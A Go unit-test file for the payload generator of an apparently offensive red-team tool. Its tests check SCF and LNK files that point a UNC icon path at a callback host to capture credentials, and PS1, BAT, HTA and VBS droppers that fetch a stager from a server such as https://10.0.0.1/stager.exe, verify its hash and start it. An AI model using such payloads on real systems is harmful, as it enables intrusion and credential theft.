package payload

import (
	"bytes"
	"crypto/sha256"
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const testDownloadSHA256 = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

func TestSCF(t *testing.T) {
	cfg := Config{Type: TypeSCF, Callback: "10.10.10.1"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("SCF generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, `[Shell]`) {
		t.Error("SCF missing [Shell] header")
	}
	if !contains(s, `IconFile=\\10.10.10.1\share\icon.ico`) {
		t.Error("SCF missing IconFile UNC path")
	}
	if !contains(s, `Command=2`) {
		t.Error("SCF missing Command=2")
	}
}

func TestSCFNoCallback(t *testing.T) {
	cfg := Config{Type: TypeSCF}
	_, err := Generate(cfg)
	if err == nil {
		t.Error("SCF without --callback should fail")
	}
}

func TestPS1Download(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Fingerprint: "AB:CD:EF", DownloadSHA256: testDownloadSHA256}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "https://10.0.0.1/stager.exe") {
		t.Errorf("PS1 missing download URL, got: %s", s)
	}
	if !contains(s, "Get-FileHash -Algorithm SHA256") || !contains(s, testDownloadSHA256) {
		t.Errorf("PS1 missing SHA-256 verification, got: %s", s)
	}
	assertHashBeforeStart(t, s)
	if !contains(s, "10.0.0.1:11601 -fp AB:CD:EF") {
		t.Errorf("PS1 missing agent args, got: %s", s)
	}
}

func TestPS1CustomDownload(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Download: "https://downloads.example/stager.exe", DownloadSHA256: testDownloadSHA256}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "https://downloads.example/stager.exe") {
		t.Errorf("PS1 missing custom download URL, got: %s", s)
	}
}

func TestPS1DownloadRequiresHash(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601"}
	if _, err := Generate(cfg); err == nil {
		t.Error("PS1 download without a trusted SHA-256 should fail")
	}
}

func TestPS1HTTPRequiresExplicitOptIn(t *testing.T) {
	cfg := Config{
		Type:           TypePS1,
		Server:         "10.0.0.1:11601",
		Download:       "http://10.0.0.1/stager.exe",
		DownloadSHA256: testDownloadSHA256,
	}
	if _, err := Generate(cfg); err == nil {
		t.Error("PS1 plain HTTP download without explicit opt-in should fail")
	}

	cfg.AllowInsecureDownload = true
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 explicitly allowed HTTP generation failed: %v", err)
	}
	if !contains(string(data), testDownloadSHA256) {
		t.Error("PS1 explicitly allowed HTTP download must retain SHA-256 verification")
	}
}

func TestPS1StagerComputesHash(t *testing.T) {
	stagerData := []byte("TRUSTED_STAGER")
	tmpFile := filepath.Join(t.TempDir(), "stager.bin")
	if err := os.WriteFile(tmpFile, stagerData, 0644); err != nil {
		t.Fatal(err)
	}
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Stager: tmpFile}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 generation with trusted stager failed: %v", err)
	}
	expected := fmt.Sprintf("%x", sha256.Sum256(stagerData))
	if !contains(string(data), expected) {
		t.Errorf("PS1 missing computed stager SHA-256 %s", expected)
	}
}

func TestPS1RejectsInvalidHash(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", DownloadSHA256: "not-a-sha256"}
	if _, err := Generate(cfg); err == nil {
		t.Error("PS1 download with an invalid SHA-256 should fail")
	}
}

func TestPS1Embedded(t *testing.T) {
	tmpFile := filepath.Join(t.TempDir(), "stager.bin")
	if err := os.WriteFile(tmpFile, []byte("FAKESTAGER"), 0644); err != nil {
		t.Fatal(err)
	}
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Embed: tmpFile}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 embedded generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "FromBase64String") {
		t.Errorf("PS1 embedded missing base64 decode, got: %s", s)
	}
	if !contains(s, "10.0.0.1:11601") {
		t.Errorf("PS1 embedded missing server address, got: %s", s)
	}
}

func TestBATDownload(t *testing.T) {
	cfg := Config{Type: TypeBAT, Server: "10.0.0.1:11601", DownloadSHA256: testDownloadSHA256}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("BAT generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "@echo off") {
		t.Errorf("BAT missing @echo off, got: %s", s)
	}
	if !contains(s, "https://10.0.0.1/stager.exe") {
		t.Errorf("BAT missing download URL, got: %s", s)
	}
	if !contains(s, "Get-FileHash -Algorithm SHA256") {
		t.Errorf("BAT missing SHA-256 verification, got: %s", s)
	}
	assertHashBeforeStart(t, s)
}

func TestHTADownload(t *testing.T) {
	cfg := Config{Type: TypeHTA, Server: "10.0.0.1:11601", DownloadSHA256: testDownloadSHA256}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("HTA generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "Window_OnLoad") {
		t.Errorf("HTA missing Window_OnLoad, got: %s", s)
	}
	if !contains(s, "https://10.0.0.1/stager.exe") {
		t.Errorf("HTA missing download URL, got: %s", s)
	}
	if !contains(s, "Get-FileHash -Algorithm SHA256") {
		t.Errorf("HTA missing SHA-256 verification, got: %s", s)
	}
	assertHashBeforeStart(t, s)
}

func TestVBSDownload(t *testing.T) {
	cfg := Config{Type: TypeVBS, Server: "10.0.0.1:11601", DownloadSHA256: testDownloadSHA256}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("VBS generation failed: %v", err)
	}
	s := string(data)
	if !contains(s, "MSXML2.XMLHTTP") {
		t.Errorf("VBS missing MSXML2.XMLHTTP, got: %s", s)
	}
	if !contains(s, "https://10.0.0.1/stager.exe") {
		t.Errorf("VBS missing download URL, got: %s", s)
	}
	if !contains(s, "Get-FileHash -Algorithm SHA256") {
		t.Errorf("VBS missing SHA-256 verification, got: %s", s)
	}
	assertHashBeforeStart(t, s)
}

func TestLNKCapture(t *testing.T) {
	cfg := Config{Type: TypeLNK, Callback: "10.10.10.1"}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("LNK capture generation failed: %v", err)
	}
	if len(data) == 0 {
		t.Error("LNK capture generated empty data")
	}
}

func TestLNKExecute(t *testing.T) {
	cfg := Config{Type: TypeLNK, Server: "10.0.0.1:11601", Callback: "10.10.10.1", DownloadSHA256: testDownloadSHA256}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("LNK execute generation failed: %v", err)
	}
	if len(data) == 0 {
		t.Error("LNK execute generated empty data")
	}
	if !bytes.Contains(data, stringToUTF16LE("Get-FileHash -Algorithm SHA256")) ||
		!bytes.Contains(data, stringToUTF16LE(testDownloadSHA256)) {
		t.Error("LNK execute payload missing SHA-256 verification")
	}
	hashIndex := bytes.Index(data, stringToUTF16LE("Get-FileHash -Algorithm SHA256"))
	startIndex := bytes.Index(data, stringToUTF16LE("Start-Process"))
	if hashIndex < 0 || startIndex < 0 || hashIndex > startIndex {
		t.Error("LNK execute payload must verify SHA-256 before starting the stager")
	}
}

func TestDLLDownloadDisabled(t *testing.T) {
	cfg := Config{Type: TypeDLL, Server: "10.0.0.1:11601"}
	if _, err := Generate(cfg); err == nil {
		t.Error("DLL download mode should fail because the native template cannot verify remote bytes")
	}
}

func TestDLLEmbed(t *testing.T) {
	tmpFile := filepath.Join(t.TempDir(), "stager.bin")
	if err := os.WriteFile(tmpFile, []byte("FAKESTAGER"), 0644); err != nil {
		t.Fatal(err)
	}
	cfg := Config{Type: TypeDLL, Embed: tmpFile}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("DLL embed generation failed: %v", err)
	}
	if data[0] != 'M' || data[1] != 'Z' {
		t.Error("DLL embed missing MZ header")
	}
	idx := bytes.LastIndex(data, []byte("BRWD"))
	if idx < 0 || idx+4 >= len(data) || data[idx+4] != dllModeEmbedded {
		t.Error("DLL embed payload missing embedded-mode configuration")
	}
}

func TestDLLNoServerNoEmbed(t *testing.T) {
	cfg := Config{Type: TypeDLL}
	_, err := Generate(cfg)
	if err == nil {
		t.Error("DLL without --server or --embed should fail")
	}
}

func TestBINNoServerNoEmbed(t *testing.T) {
	cfg := Config{Type: TypeBIN}
	_, err := Generate(cfg)
	if err == nil {
		t.Error("BIN without --server or --embed should fail")
	}
}

func TestBINDownloadDisabled(t *testing.T) {
	cfg := Config{Type: TypeBIN, Server: "10.0.0.1:11601"}
	if _, err := Generate(cfg); err == nil {
		t.Error("BIN download mode should fail because the native template cannot verify remote bytes")
	}
}

func TestBINEmbedded(t *testing.T) {
	tmpFile := filepath.Join(t.TempDir(), "stager.bin")
	stagerData := []byte("FAKE_STAGER_DATA_FOR_TEST")
	if err := os.WriteFile(tmpFile, stagerData, 0644); err != nil {
		t.Fatal(err)
	}
	cfg := Config{Type: TypeBIN, Embed: tmpFile}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("BIN embedded generation failed: %v", err)
	}
	if len(data) == 0 {
		t.Error("BIN embedded payload is empty")
	}
	if !bytes.Contains(data, []byte("BRWD")) {
		t.Error("BIN embedded payload missing BRWD config marker")
	}
	idx := bytes.LastIndex(data, []byte("BRWD"))
	if idx < 0 || idx+4 >= len(data) || data[idx+4] != binModeEmbedded {
		t.Error("BIN embed payload missing embedded-mode configuration")
	}
	embedded := base64.StdEncoding.EncodeToString(stagerData)
	if !bytes.Contains(data, []byte(embedded)) {
		t.Error("BIN embedded payload missing embedded stager data")
	}
}

func TestNoServerRequired(t *testing.T) {
	types := []PayloadType{TypeHTA, TypeBAT, TypePS1, TypeVBS}
	for _, pt := range types {
		cfg := Config{Type: pt}
		_, err := Generate(cfg)
		if err == nil {
			t.Errorf(" type %s without --server should fail", pt)
		}
	}
}

func TestEmbedAndStager(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Embed: "fake", Stager: "fake"}
	_, err := Generate(cfg)
	if err == nil {
		t.Error("using both --embed and --stager should fail")
	}
}

func TestWSTransport(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", Transport: "ws", DownloadSHA256: testDownloadSHA256}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 ws transport failed: %v", err)
	}
	s := string(data)
	if !contains(s, "-t ws") {
		t.Errorf("PS1 missing -t ws flag, got: %s", s)
	}
}

func TestNoTLS(t *testing.T) {
	cfg := Config{Type: TypePS1, Server: "10.0.0.1:11601", NoTLS: true, DownloadSHA256: testDownloadSHA256}
	data, err := Generate(cfg)
	if err != nil {
		t.Fatalf("PS1 noTLS failed: %v", err)
	}
	s := string(data)
	if !contains(s, "-no-tls") {
		t.Errorf("PS1 missing -no-tls, got: %s", s)
	}
}

func contains(s, substr string) bool {
	return len(s) >= len(substr) && (s == substr || len(s) > 0 && containsSubstr(s, substr))
}

func containsSubstr(s, substr string) bool {
	for i := 0; i <= len(s)-len(substr); i++ {
		if s[i:i+len(substr)] == substr {
			return true
		}
	}
	return false
}

func assertHashBeforeStart(t *testing.T, payload string) {
	t.Helper()
	hashIndex := strings.Index(payload, "Get-FileHash -Algorithm SHA256")
	startIndex := strings.Index(payload, "Start-Process")
	if hashIndex < 0 || startIndex < 0 || hashIndex > startIndex {
		t.Error("payload must verify SHA-256 before starting the stager")
	}
}
